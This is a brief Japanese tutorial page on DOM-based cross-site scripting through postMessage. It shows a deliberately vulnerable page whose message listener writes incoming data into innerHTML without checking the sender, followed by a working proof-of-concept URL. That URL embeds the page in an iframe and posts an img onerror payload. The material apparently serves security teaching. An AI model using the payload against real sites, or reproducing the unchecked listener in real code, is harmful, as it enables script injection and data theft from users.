## クロスサイトスクリプティング(XSS) DOM

postMessageのDOM based XSS

## 脆弱なソースコード (PHP)

```
<div class="box">postMessageのXSS<br>
<form method="get" action="">search
<input name="word" type="text">
<input type="submit">
</form>
<span id="ads">
SECRET data is here
</span>
<script>
window.addEventListener('message', function(e) {
       document.getElementById('ads').innerHTML = e.data;
})
</script>
</div>
```

## 攻撃方法

### 別のサイトのiframeに埋めこんでpostMessageする

`https://bogus.jp/xss/normalxss.php?cmd=%3Ciframe%20src=%22http://localhost:9001/xss-postmessage.php%22%20onload=%22this.contentWindow.postMessage(%27%3Cimg%20src=1%20onerror=alert(document.domain)%3E%27,%27*%27)%22%3E`

